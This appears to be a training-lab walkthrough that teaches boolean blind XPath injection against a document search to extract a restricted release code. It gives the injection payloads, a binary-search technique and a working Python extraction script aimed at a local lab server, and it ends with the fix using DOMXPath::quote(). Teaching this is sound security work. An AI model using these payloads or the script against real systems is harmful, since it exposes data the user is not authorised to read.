# BLIND-01 · Document search: boolean blind extraction

**Goal:** open the restricted board pack DOC-2026-0187 through its release form, using its release code.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0.

## 1. Find the oracle

Sign in as `jordan.reyes` and open **Documents → Search**. The search runs XPath over the whole registry, then
removes everything you are not cleared for, so restricted documents never appear. Errors look like an empty
result.

```text
/registry/document[contains(concat(title,' ',keywords),'{q}')]
```

Compare these two searches:

| Search | Result |
|---|---|
| `policy') and ('a'='a` | the policy documents |
| `policy') and ('a'='b` | "No documents match your search." |

You control a true/false question.

## 2. Ask about the release code

Any node of the registry can appear in the condition. The board pack's release code is at
`/registry/document[@id='DOC-2026-0187']/release/@code` (8 characters from `ABCDEFGHJKLMNPQRSTUVWXYZ23456789`).

A linear test of each character works:

```text
policy') and substring(/registry/document[@id='DOC-2026-0187']/release/@code,1,1)='K' and ('a'='a
```

It is faster to binary-search the character's position in the alphabet. In XPath 1.0 `'b' > 'a'` is **false**
(relational operators compare numbers), so compare positions instead:

```text
policy') and string-length(substring-before('ABCDEFGHJKLMNPQRSTUVWXYZ23456789', substring(/registry/document[@id='DOC-2026-0187']/release/@code,1,1))) < 16 and ('a'='a
```

Five questions find each character: about 40 requests for the whole code. A proxy's repeater or a short script
does this comfortably:

```python
import requests, urllib.parse
s = requests.Session()   # sign in first (CSRF token from /login), then:
A = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
def true(cond):
    q = f"policy') and ({cond}) and ('a'='a"
    return "No documents match" not in s.get("http://127.0.0.1:8780/documents/search?q=" + urllib.parse.quote(q)).text
code = ""
for n in range(1, 9):
    lo, hi = 0, len(A)
    while hi - lo > 1:
        mid = (lo + hi) // 2
        c = f"string-length(substring-before('{A}', substring(/registry/document[@id='DOC-2026-0187']/release/@code,{n},1))) < {mid}"
        lo, hi = (lo, mid) if true(c) else (mid, hi)
    code += A[lo]
print(code)
```

## 3. Use the code

Open `/documents/DOC-2026-0187`. The page asks for the release code from your invitation. Enter the code you
extracted: the board pack opens and the lab is solved. The form allows 10 attempts per 5 minutes.

## 4. The patched build

The secure search builds the same expression with the value inserted as a literal made by `DOMXPath::quote()`, so
your input is only ever text to look for. Authorization of the results was already correct; it was the query that
leaked.
